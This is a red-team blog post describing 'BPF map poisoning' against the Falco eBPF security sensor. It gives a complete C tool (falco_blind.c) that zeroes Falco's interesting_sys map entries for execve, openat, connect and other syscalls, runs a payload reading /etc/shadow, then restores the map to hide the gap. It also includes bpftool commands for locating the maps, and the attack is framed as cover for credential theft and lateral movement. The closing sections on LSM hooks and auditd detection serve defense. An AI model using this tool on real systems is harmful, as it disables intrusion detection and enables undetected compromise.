---
title: "BPF Map Poisoning: Attacking Falco from the Inside"
date: 2026-07-06T00:00:00-03:00
description: "Rewriting Falco's BPF map state from userspace to suppress syscall monitoring without touching the eBPF program."
categories: [Malware]
tags: [EDR Evasion, eBPF, Falco, Linux, Red Team]
author: 0xMatheuZ
draft: false
ShowToc: true
TocOpen: true
UseHugoToc: true
cover:
  image: "https://i.imgur.com/XRgNMvW.png"
---

![imgur](https://i.imgur.com/0Tyj00A.gif)

Traditional EDR evasion methods include using anonymous `mmap` rather than files; making direct syscalls so as to avoid libc interception; and using `memfd_create` so that `fanotify` never sees a filename. Avoid the scope of EDR scrutiny.

Map poisoning is used to change the scope of a sensor's observation by changing a sensor's map.

I demonstrated this using Falco. It can be done on all eBPF based sensors where BPF maps are used to hold a sensor's state and there is no `security_bpf_map` enforcement in place.

## How eBPF EDRs work

Both Falco and Tetragon utilise eBPF to collect data from within the kernel. Sensors differ in their method of interception, Elastic uses technologies including kprobes and/or fentry, whereas Falco's new eBPF sensor utilises syscall tracepoints (such as `sys_enter` and `sys_exit`) for interception. Events are then filtered and output, with Falco assessing these in user space using a set of rules.

State can be maintained between eBPF programme executions via BPF maps. Again, these exist in kernel space and facilitate communication between eBPF programmes and userspace.

Map data can be read and updated by eBPF programmes using functions including `bpf_map_lookup_elem` and `bpf_map_update_elem`. Userspace programmes can also communicate with maps using the `bpf(2)` system call.

Various data can be stored in BPF maps by an eBPF sensor, examples are shown below.

| Map name | Type | Description |
|---|---|---|
| `interesting_sys` | array[512] | Determines which syscalls are observed. Index: syscall number. Value: 1 (observe) or 0 (ignore). |
| `trusted_pids` | hash | PIDs which the EDR should ignore. |
| `syscall_exit_ta` | prog_array | Tail call map which directs execution to separate programs for each syscall. |
| ring buffer | ringbuf | Medium for transferring events from the kernel to userspace. |
| `capture_settings` | array | Runtime settings. |

Whilst these are not restricted to internal usage only, they are generated using the standard `bpf()` syscall. Any process which has been granted `CAP_BPF` or `CAP_SYS_ADMIN` can also open and update these. This is how the BPF API functions.

## Attack

Should the eBPF programme utilised by an EDR reference the `interesting_sys` array to decide whether to output an event, then updating this array so that relevant array elements are nullified will cause the eBPF programme to see 0s and exit early. No event will be output. However, the EDR continues to intercept all syscalls, but now silently ignores those syscalls whose relevant array elements have been nullified.

If an EDR includes a `trusted_pids` hash map, adding your PID to this causes the EDR to ignore events from your process irrespective of the syscalls it makes. Although highly focussed, this is subject to the presence of a `trusted_pids` map.

Generally though, `interesting_sys` array element nullification is employed. All processes on a system will then be ignored for those syscalls for which array elements have been nullified. Although more potent, from a SIEM perspective, total non-emission of `execve` events is likely to arouse suspicion particularly if there is a baseline in place.

We nullify elements in `interesting_sys` using a save, blind and restore sequence. Firstly, read the existing data; secondly, nullify the relevant elements; thirdly, execute our payload; and finally, re-apply the original data.

## Reconnaissance: Determining map IDs

Retrieve map IDs:

```bash
sudo bpftool map list | grep -E "interesting_sys|syscall_exit_ta"
```

![map recon output](/img/falco-bpf-poison/map-recon.png)

As shown, `interesting_sys` is map **155** and `syscall_exit_ta` is map **153**. We supply these IDs to our tool.

Should you not already know map names, wider reconnaissance can be performed:

```bash
sudo bpftool map list -j | python3 -c "
import sys, json
for m in json.load(sys.stdin):
    if m.get('type') in ('hash', 'array', 'percpu_hash', 'lru_hash'):
        key = m.get('bytes_key', m.get('key_size', '?'))
        val = m.get('bytes_value', m.get('value_size', '?'))
        print(f\"Map {m['id']}: {m['type']} name={m.get('name','')} key={key}B val={val}B max={m.get('max_entries','?')}\")
"
```

Hash maps with these properties are likely to represent a list of permitted PIDs. Arrays with a max entry count of 512 and `bytes_value` of 1 are typically used for syscall flags (for example `interesting_sys`).

Programme and map references:

```bash
sudo bpftool prog list
# then for each suspicious program:
sudo bpftool prog show id <prog_id>
# Output includes: map_ids 153 155 156 ...
```

Prior to updating `interesting_sys`:

```bash
sudo bpftool map dump id 155 | head -20
# key: 00 00 00 00
# value: 01          <- syscall 0 (read) monitored
# key: 01 00 00 00
# value: 01          <- syscall 1 (write) monitored
# key: 3b 00 00 00
# value: 01          <- syscall 59 (execve) monitored
```

All elements with a value of `01` are currently observed. Nullifying these causes Falco to become blind to those syscalls.

## Normal Falco operation

During my baseline testing, Falco issued an alert when the test process accessed `/etc/shadow`.

![Falco detects /etc/shadow access](/img/falco-bpf-poison/falco-detecting-normal.png)

On the left-hand terminal, `cat /etc/shadow` is executed at `16:46:12`. Simultaneously, the right-hand terminal displays the `Sensitive file opened for reading` alert from Falco.

![Full detail of Falco alert](/img/falco-bpf-poison/falco-alert-detail.png)

This highlights that `file=/etc/shadow`, `process=cat`, `user_uid=0` and `evt_type=openat`.

## Suppressing syscalls: falco_blind.c

Each element in the 512-element `interesting_sys` array represents a particular syscall. A value of `1` means that Falco will observe the associated syscall; `0` means that it will ignore it.

Falco's eBPF code will check the value of `interesting_sys[syscall_nr]` on intercepting a syscall. If this proves to be `0`, then the code will terminate immediately and no event will be generated. Further hooking, analysis and data logging will not happen.

By zeroing out entries within `interesting_sys` that relate to your payload's syscalls, you effectively hide these syscalls from Falco.

Whilst this does work, if you are analysing event numbers then the absence of `execve` events will clearly be noticeable. So it is preferable to back up the original data, zero out the appropriate entries and run the payload. Finally, restore the backed up data. There will then only be a short gap in event generation compared to a long period of inactivity.

Syscalls to be suppressed:

| Nr | Syscall | Reason |
|---|---|---|
| 59 | execve | Execution of a process |
| 322 | execveat | Variation of execve which is relative to a file descriptor |
| 257 | openat | Opening files (including /etc/shadow) |
| 2 | open | Older variation of open() |
| 42 | connect | Establishing outgoing network connections |
| 41 | socket | Creating a socket |
| 0 | read | Reading from a file |
| 1 | write | Writing to a file |

The tool accepts two map IDs, for `interesting_sys` and `syscall_exit_ta`, and on initialisation opens file descriptors for both; if either ID is incorrect, an error is returned at this point. Only `interesting_sys` is then written to, as the `syscall_exit_ta` verification serves as a basic validation step, if this can be opened, then the correct instance of Falco and appropriate privilege level is in use.

```c
#define _GNU_SOURCE
#include <linux/bpf.h>
#include <sys/syscall.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <stddef.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>

static const uint32_t targets[] = {
    59, 322, 257, 2, 42, 41, 0, 1,
};
#define NTARGETS (sizeof(targets)/sizeof(targets[0]))

#define BPF_ATTR_SZ(last_field) \
    (offsetof(union bpf_attr, last_field) + sizeof(((union bpf_attr *)0)->last_field))

static int bpf_fd(uint32_t id) {
    union bpf_attr a; memset(&a, 0, sizeof(a));
    a.map_id = id;
    return (int)syscall(__NR_bpf, BPF_MAP_GET_FD_BY_ID, &a, BPF_ATTR_SZ(map_id));
}

static int map_lookup(int fd, uint32_t key, void *val) {
    union bpf_attr a; memset(&a, 0, sizeof(a));
    a.map_fd = (uint32_t)fd;
    a.key    = (uint64_t)(uintptr_t)&key;
    a.value  = (uint64_t)(uintptr_t)val;
    return (int)syscall(__NR_bpf, BPF_MAP_LOOKUP_ELEM, &a, BPF_ATTR_SZ(value));
}

static int map_update(int fd, uint32_t key, const void *val) {
    union bpf_attr a; memset(&a, 0, sizeof(a));
    a.map_fd = (uint32_t)fd;
    a.key    = (uint64_t)(uintptr_t)&key;
    a.value  = (uint64_t)(uintptr_t)val;
    a.flags  = BPF_ANY;
    return (int)syscall(__NR_bpf, BPF_MAP_UPDATE_ELEM, &a, BPF_ATTR_SZ(flags));
}

int main(int argc, char *argv[]) {
    if (argc < 3) {
        fprintf(stderr, "usage: %s <interesting_sys_id> <syscall_exit_ta_id>\n", argv[0]);
        return 1;
    }

    int fd_isys = bpf_fd((uint32_t)atoi(argv[1]));
    int fd_eta  = bpf_fd((uint32_t)atoi(argv[2]));
    if (fd_isys < 0) { perror("open interesting_sys"); return 1; }
    if (fd_eta  < 0) { perror("open syscall_exit_ta"); return 1; }

    uint8_t saved[NTARGETS];
    uint8_t zero = 0;

    for (size_t i = 0; i < NTARGETS; i++) {
        if (map_lookup(fd_isys, targets[i], &saved[i]) < 0) {
            fprintf(stderr, "[!] lookup failed for syscall %u: %s\n", targets[i], strerror(errno));
            return 1;
        }
        printf("[save]  syscall %3u  original=%u\n", targets[i], saved[i]);
    }

    for (size_t i = 0; i < NTARGETS; i++) {
        map_update(fd_isys, targets[i], &zero);
        printf("[blind] syscall %3u\n", targets[i]);
    }
    printf("[*] Falco blinded for %zu syscalls. Running payload...\n\n", NTARGETS);

    system("/bin/sh -c 'cat /etc/shadow; id; whoami'");

    printf("\n[*] Restoring...\n");
    for (size_t i = 0; i < NTARGETS; i++) {
        if (map_update(fd_isys, targets[i], &saved[i]) == 0)
            printf("[restore] syscall %3u -> %u\n", targets[i], saved[i]);
        else
            fprintf(stderr, "[!] restore failed for syscall %u\n", targets[i]);
    }

    printf("[*] Done. Falco is monitoring again.\n");
    return 0;
}
```

Only `interesting_sys` is modified, and as this is the first thing that Falco's eBPF programme assesses, nullifying an element is sufficient to effectively disable the whole detection mechanism for that syscall.

```bash
gcc -O2 -o falco_blind falco_blind.c
sudo ./falco_blind 155 153
```

## Falco's event flow interruption

On the left, our payload executes at `17:04:02` with full exposure of `/etc/shadow`, the user here has `uid=0` (root) and `whoami` confirms this, with restoration successfully completed. On the right, Falco's logs indicate alerts were issued at `16:46:12`, `16:58:19` and `17:01:06` etc, however at `17:04` there is total silence.

![falco_blind executing, /etc/shadow fully exposed. No Falco alert.](/img/falco-bpf-poison/blind-no-alert.png)

Although Falco and its eBPF programme remained operational, expected alerts were no longer issued.

Post-restoration, `cat /etc/shadow` is executed at `17:05:53`:

![Falco resumes detection post-restoration](/img/falco-bpf-poison/falco-restored.png)

Falco issued a further alert at `17:05:53` having restored the map data. Throughout the test, Falco continued to operate.

## Why this is effective

Writing to BPF maps from userspace is typically and officially achieved using `bpf(BPF_MAP_UPDATE_ELEM)`, which is precisely how the Falco agent updates the tool's settings in real-time.

As mentioned previously, there is no mechanism by which Falco's eBPF programme can recognise the difference between a genuine update and an attacker's modification of Falco's observation settings.

Both updates utilise the same function `BPF_MAP_UPDATE_ELEM` and both necessitate the same permissions, with no authentication or map ownership checking performed within the kernel API.

Within `bpf`, an attacker and an EDR agent are equivalent.

## Privilege

`CAP_BPF` or `CAP_SYS_ADMIN` privileges are required, as the `BPF_MAP_GET_FD_BY_ID` command is unconditionally privileged; the sysctl variable `kernel.unprivileged_bpf_disabled` affects `BPF_PROG_LOAD` and socket filters, but not map handling. Some sort of privilege is therefore needed, for example a root shell, a process with more privileges or past privesc.

I used the modern eBPF driver for Falco, configured using `engine.kind=modern_ebpf` and running as the `falco-modern-bpf.service`, which uses kernel BTF.

Whilst you may have root access on a host where Falco has been deployed, you can then perform lateral movement, steal credentials and/or add persistence, without falling foul of normal alerts.

## security_bpf_map LSM hook

The kernel provides a hook which entirely prevents this attack. Called `security_bpf_map`, this is executed by the kernel prior to allowing access to a particular map when a process issues a `bpf(BPF_MAP_UPDATE_ELEM)` call. An LSM or BPF LSM programme can then be used to ensure that only the Falco agent process is permitted to update Falco's maps. All other processes receive the `-EPERM` response.

Ensure there are no LSM BPF programs loaded before updating a map:

```bash
sudo bpftool prog list | grep lsm
```

Manually check the update has been applied:

```bash
sudo bpftool map update id 155 key hex 3b 00 00 00 value hex 00
# Operation not permitted = security_bpf_map is enforced, maps are protected
# No error = maps are open, technique works
```

Whilst Falco does not typically enforce such a high degree of security by default, it is still advisable to do so.

## Forensics

An `auditd` rule can be configured to capture data on `bpf()` (including `BPF_MAP_UPDATE_ELEM`) related syscalls:

```bash
auditctl -a always,exit -F arch=b64 -S bpf -k bpf_map_write
ausearch -k bpf_map_write
```

`audit.log` will provide details of both the PID and UID of the process making the `bpf()` syscall along with the relevant syscall number, though further investigation is then necessary to identify which map was modified and its owner.

Disruption to event flow is also typically indicative of a security incident. Assuming that your SIEM has an understanding of the baseline frequency (for example, per minute) at which your Falco instance produces `execve` or `openat` events, then a notable decrease in this number should be investigated even if no alert is raised.

---[ Rootkit Researchers ] --

https://discord.gg/66N5ZQppU7

## References

- [Falco source: interesting_sys map definition](https://github.com/falcosecurity/libs)
- [Linux bpf(2) man page](https://man7.org/linux/man-pages/man2/bpf.2.html)
- [kernel/bpf/syscall.c: security_bpf_map hook](https://elixir.bootlin.com/linux/latest/source/kernel/bpf/syscall.c)
- [Tetragon: BPF map access control](https://github.com/cilium/tetragon)
- [bpftool documentation](https://github.com/libbpf/bpftool)
